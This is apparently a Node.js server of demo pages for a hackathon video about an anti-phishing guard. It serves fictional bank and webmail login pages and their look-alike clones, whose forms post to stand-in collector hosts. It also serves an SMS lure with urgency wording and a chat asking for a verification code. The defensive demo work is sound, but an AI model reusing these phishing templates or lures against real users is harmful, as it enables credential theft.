// Demo pages for the video, served by Host header on :8099. Fictional brands only, DEMO badge on every page.
// Open them in a browser started with --host-resolver-rules="MAP * 127.0.0.1:8099, EXCLUDE localhost" (scripts/demo.sh).
// Never deploy these pages publicly: they exist to show the guard, not to be reused.
import { createServer } from 'node:http';

const PORT = Number(process.env.DEMO_PORT ?? 8099);
// DEMO_LAN=1 lets a phone on the same private network (use a phone hotspot, not venue Wi-Fi) reach the pages.
const BIND = process.env.DEMO_LAN === '1' ? '0.0.0.0' : '127.0.0.1';

const DEMO_BADGE = `<div style="position:fixed;bottom:12px;left:12px;z-index:10;background:#E5484D;color:#fff;font:700 12px/1.2 Arial,sans-serif;padding:6px 10px;border-radius:6px;letter-spacing:.03em">DEMO · fictional brand · TuniHack 12.0</div>`;

const BET_LOGO = `<svg width="44" height="44" viewBox="0 0 44 44" aria-hidden="true"><rect width="44" height="44" rx="11" fill="#FFFFFF"/><circle cx="22" cy="22" r="15" fill="none" stroke="#1B5E3A" stroke-width="3"/><text x="22" y="27" text-anchor="middle" font-family="Georgia,serif" font-weight="700" font-size="12" fill="#1B5E3A">BET</text></svg>`;

/** BET Bank e-banking login. variant: official | clone (same look and name) | visual (same look, name never written). */
function betBankPage(variant) {
  const showName = variant !== 'visual';
  const name = showName ? 'BET Bank' : '';
  const title = showName ? 'BET Bank · Espace client' : 'Espace client';
  const action = variant === 'official' ? '/session' : variant === 'clone' ? 'http://collect-bt-secure.top/save' : '/s';
  const alert = variant === 'official' ? '' : `<div style="background:#FFF4E5;border:1px solid #F1C27D;color:#7A4B00;border-radius:10px;padding:12px 14px;font-size:14px;margin-bottom:18px">⚠️ Suite à une activité inhabituelle, votre accès e-banking a été <b>suspendu</b>. Identifiez-vous sous 24h pour le réactiver.</div>`;
  return `<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>${title}</title>
<style>
*{box-sizing:border-box}body{margin:0;font-family:"Segoe UI",Arial,sans-serif;background:#F2F5F3;color:#14261C}
header{background:#1B5E3A;color:#fff}.bar{max-width:1100px;margin:0 auto;display:flex;align-items:center;gap:14px;padding:14px 24px}
.brand{font:700 22px Georgia,serif;color:#fff}.nav{margin-left:auto;display:flex;gap:22px;font-size:14px;opacity:.9}
.gold{height:4px;background:#C9A227}
main{max-width:1100px;margin:40px auto;display:grid;grid-template-columns:1.1fr .9fr;gap:40px;padding:0 24px}
.hero h1{font:700 34px/1.2 Georgia,serif;color:#1B5E3A;margin:10px 0 14px}.hero p{font-size:16px;line-height:1.6;color:#3B4A41}
.tiles{display:grid;grid-template-columns:repeat(3,1fr);gap:12px;margin-top:26px}.tile{background:#fff;border-radius:12px;padding:14px;font-size:13px;color:#3B4A41;border:1px solid #E1E8E3}
.tile b{display:block;color:#1B5E3A;font-size:15px;margin-bottom:4px}
.card{background:#fff;border-radius:16px;padding:28px;box-shadow:0 10px 30px rgba(20,38,28,.10);border-top:4px solid #C9A227}
.card h2{margin:0 0 6px;font:700 22px Georgia,serif;color:#1B5E3A}.card p.sub{margin:0 0 20px;color:#5D6B62;font-size:14px}
label{display:block;font-size:13px;font-weight:600;margin:14px 0 6px;color:#2A3A30}
input{width:100%;padding:12px 14px;border:1px solid #C9D4CD;border-radius:10px;font-size:15px}
input:focus{outline:2px solid #C9A227;border-color:#C9A227}
button{width:100%;margin-top:20px;padding:13px;border:0;border-radius:10px;background:#1B5E3A;color:#fff;font-weight:700;font-size:15px;cursor:pointer}
.links{display:flex;justify-content:space-between;margin-top:14px;font-size:13px}.links a{color:#1B5E3A}
footer{text-align:center;color:#6B7A70;font-size:12px;padding:30px}
</style></head><body>
<header><div class="bar">${BET_LOGO}<span class="brand">${name}</span><nav class="nav"><span>Particuliers</span><span>Professionnels</span><span>Agences</span><span>Aide</span></nav></div><div class="gold"></div></header>
<main>
  <section class="hero"><span style="color:#C9A227;font-weight:700;font-size:13px;letter-spacing:.08em">E-BANKING</span>
    <h1>Votre banque, partout en Tunisie.</h1>
    <p>Consultez vos comptes, faites vos virements et payez vos factures en toute sécurité, 24h/24.</p>
    <div class="tiles"><div class="tile"><b>Virements</b>Instantanés entre vos comptes</div><div class="tile"><b>Cartes</b>Bloquez votre carte en un clic</div><div class="tile"><b>Factures</b>STEG, SONEDE, téléphone</div></div>
  </section>
  <section class="card">${alert}
    <h2>Espace client</h2><p class="sub">Connectez-vous à votre e-banking.</p>
    <form method="post" action="${action}">
      <label for="u">Identifiant client</label><input id="u" name="username" autocomplete="username" placeholder="Ex. 10234567">
      <label for="p">Mot de passe</label><input id="p" name="password" type="password" autocomplete="current-password">
      <button type="submit">Se connecter</button>
      <div class="links"><a href="#">Mot de passe oublié ?</a><a href="#">Activer mon accès</a></div>
    </form>
  </section>
</main>
<footer>© 2026 ${showName ? 'Banque Exemple de Tunisie (BET Bank) · fictional bank' : 'Tous droits réservés'}</footer>
${DEMO_BADGE}</body></html>`;
}

/** Phone mock-up showing the SMS lure (scene 1 of the video). */
const smsPage = () => `<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>Messages (DEMO)</title>
<style>body{margin:0;min-height:100vh;display:grid;place-items:center;background:#E9ECEF;font-family:"Segoe UI",Arial,sans-serif}
.phone{width:360px;height:700px;background:#fff;border-radius:40px;border:10px solid #111;overflow:hidden;display:flex;flex-direction:column;box-shadow:0 20px 50px rgba(0,0,0,.25)}
.top{padding:18px 16px 12px;border-bottom:1px solid #eee;text-align:center}.av{width:44px;height:44px;border-radius:50%;background:#1B5E3A;color:#fff;display:grid;place-items:center;margin:0 auto 6px;font:700 13px Georgia,serif}
.name{font-weight:600}.num{font-size:12px;color:#888}.thread{flex:1;padding:16px;background:#fafafa}
.time{text-align:center;font-size:11px;color:#999;margin:8px 0}.msg{background:#E9E9EB;border-radius:18px;padding:10px 14px;max-width:85%;font-size:15px;line-height:1.45}
.msg a{color:#0B57D0;word-break:break-all}</style></head><body>
<div class="phone"><div class="top"><div class="av">BET</div><div class="name">BET-Bank</div><div class="num">SMS</div></div>
<div class="thread"><div class="time">Aujourd'hui 09:41</div>
<div class="msg">BET Bank: Sallem, compte mte3ek mbloki 3la khater activité ghriba. Odkhol tawa w akked les informations mte3ek 9bal 24h: <a href="http://betbank-verification.xyz/login">http://betbank-verification.xyz/login</a></div></div></div>
${DEMO_BADGE}</body></html>`;

/** Chat where a "friend" asks for the code (scene 4). */
const chatPage = () => `<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>Messagerie (DEMO)</title>
<style>body{margin:0;height:100vh;display:flex;font-family:"Segoe UI",Arial,sans-serif;background:#EEF1F4}
aside{width:300px;background:#fff;border-right:1px solid #E3E7EB}.me{padding:18px;font-weight:700;border-bottom:1px solid #eee}
.contact{display:flex;gap:10px;align-items:center;padding:14px 18px;background:#F2F6FA}.av{width:40px;height:40px;border-radius:50%;background:#8E6CC8;color:#fff;display:grid;place-items:center;font-weight:700}
.chat{flex:1;display:flex;flex-direction:column}.head{background:#fff;padding:14px 20px;border-bottom:1px solid #E3E7EB;display:flex;gap:10px;align-items:center}
.thread{flex:1;padding:24px;display:flex;flex-direction:column;gap:10px}.in{align-self:flex-start;background:#fff;border-radius:14px;padding:10px 14px;max-width:60%;box-shadow:0 1px 2px rgba(0,0,0,.06)}
.in small{display:block;color:#999;font-size:11px;margin-top:4px}.compose{display:flex;gap:10px;padding:14px 20px;background:#fff;border-top:1px solid #E3E7EB}
.compose textarea{flex:1;resize:none;border:1px solid #D5DBE1;border-radius:22px;padding:11px 16px;font:15px "Segoe UI",Arial,sans-serif}
.compose button{border:0;background:#2F6FD6;color:#fff;border-radius:22px;padding:0 20px;font-weight:600}</style></head><body>
<aside><div class="me">Messages</div><div class="contact"><div class="av">AM</div><div><b>Amine</b><div style="font-size:12px;color:#888">nouveau numéro</div></div></div></aside>
<section class="chat"><div class="head"><div class="av">AM</div><div><b>Amine</b><div style="font-size:12px;color:#888">en ligne</div></div></div>
<div class="thread">
<div class="in">Sallem khouya, labes? 🙂<small>09:52</small></div>
<div class="in">Ghalta mni, b3atht code de vérification lel numero mte3ek 3al ghalta. Ab3athli el code elli jek tawa 3aychek, fissa3<small>09:53</small></div>
</div>
<div class="compose"><textarea id="msg" rows="1" placeholder="Écrire un message"></textarea><button type="button">Envoyer</button></div></section>
${DEMO_BADGE}</body></html>`;

/** An ordinary site with its own login: must stay untouched (scene 5). */
const forumPage = () => `<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>Forum Dev Tunisie · Connexion</title>
<style>body{margin:0;font-family:"Segoe UI",Arial,sans-serif;background:#F4F5F7;color:#1F2937}header{background:#334155;color:#fff;padding:16px 24px;font-weight:700;font-size:18px}
.card{max-width:380px;margin:60px auto;background:#fff;border-radius:14px;padding:26px;box-shadow:0 6px 20px rgba(0,0,0,.08)}
label{display:block;font-size:13px;font-weight:600;margin:14px 0 6px}input{width:100%;box-sizing:border-box;padding:11px 12px;border:1px solid #CBD5E1;border-radius:8px;font-size:15px}
button{width:100%;margin-top:18px;padding:12px;border:0;border-radius:8px;background:#334155;color:#fff;font-weight:700}</style></head><body>
<header>Forum Dev Tunisie</header><div class="card"><h2 style="margin-top:0">Connexion membre</h2>
<form method="post" action="/login"><label>Pseudo</label><input name="user" autocomplete="username"><label>Mot de passe</label><input name="password" type="password" autocomplete="current-password"><button>Se connecter</button></form></div>
${DEMO_BADGE}</body></html>`;

/** Société Exemple (DEMO) webmail. variant: official (its approved login domain) | clone (look-alike domain). */
function companyWebmailPage(variant) {
  const clone = variant === 'clone';
  const banner = clone
    ? `<div style="background:#FFF4E5;border:1px solid #F1C27D;color:#7A4B00;border-radius:10px;padding:12px 14px;font-size:14px;margin-bottom:18px">Votre boîte mail est pleine à 99 %. Reconnectez-vous pour éviter la suppression de vos messages.</div>`
    : '';
  return `<!doctype html><html lang="fr"><head><meta charset="utf-8"><title>Société Exemple - Webmail</title>
<style>body{margin:0;font-family:"Segoe UI",Arial,sans-serif;background:#EEF2F7;color:#1F2937}header{background:#4B2E83;color:#fff;padding:16px 24px;font-weight:700;font-size:18px;display:flex;align-items:center;gap:10px}
.logo{width:34px;height:34px;border-radius:8px;background:#fff;color:#4B2E83;display:grid;place-items:center;font-weight:800}
.card{max-width:400px;margin:56px auto;background:#fff;border-radius:14px;padding:28px;box-shadow:0 6px 20px rgba(0,0,0,.08)}
label{display:block;font-size:13px;font-weight:600;margin:14px 0 6px}input{width:100%;box-sizing:border-box;padding:11px 12px;border:1px solid #CBD5E1;border-radius:8px;font-size:15px}
button{width:100%;margin-top:18px;padding:12px;border:0;border-radius:8px;background:#4B2E83;color:#fff;font-weight:700}</style></head><body>
<header><span class="logo">SE</span>Société Exemple · Webmail</header><div class="card">${banner}<h2 style="margin-top:0">Connexion à votre messagerie</h2>
<form method="post" action="${clone ? 'http://mailbox-quota-save.top/in' : '/login'}"><label>Adresse e-mail</label><input name="email" type="email" autocomplete="username" placeholder="prenom.nom@societe-exemple.example">
<label>Mot de passe</label><input name="password" type="password" autocomplete="current-password"><button>Se connecter</button></form></div>
${DEMO_BADGE}</body></html>`;
}

const SITES = {
  'betbank.example': () => betBankPage('official'),
  'www.betbank.example': () => betBankPage('official'),
  'betbank-verification.xyz': () => betBankPage('clone'),
  'secure-auth-gateway.net': () => betBankPage('visual'),
  'sms.example': smsPage,
  'chat.example': chatPage,
  'forum-dev-tunisie.com': forumPage,
  // Company scenario: the demo company's approved webmail, and a copy of it (company alert + phone push).
  'mail.societe-exemple.example': () => companyWebmailPage('official'),
  'webmail-societe-exemple.xyz': () => companyWebmailPage('clone'),
};

createServer((req, res) => {
  // The mobile app's demo mode can't change the Host header, so it passes ?__host=<fictional domain>.
  const query = new URL(req.url ?? '/', 'http://demo').searchParams;
  const host = (query.get('__host') ?? (req.headers.host ?? '').split(':')[0]).toLowerCase();
  const page = SITES[host];
  if (req.method === 'POST') {
    // Demo forms never store anything.
    res.writeHead(303, { location: '/' });
    return res.end();
  }
  res.setHeader('content-type', 'text/html; charset=utf-8');
  res.setHeader('cache-control', 'no-store');
  if (!page) {
    res.statusCode = 404;
    return res.end(`<p style="font-family:Arial">No demo page for ${host.replace(/[<>&]/g, '')}. Try: ${Object.keys(SITES).join(', ')}</p>`);
  }
  res.end(page());
}).listen(PORT, BIND, () => console.log(`Demo pages on ${BIND}:${PORT}: ${Object.keys(SITES).join(', ')}`));
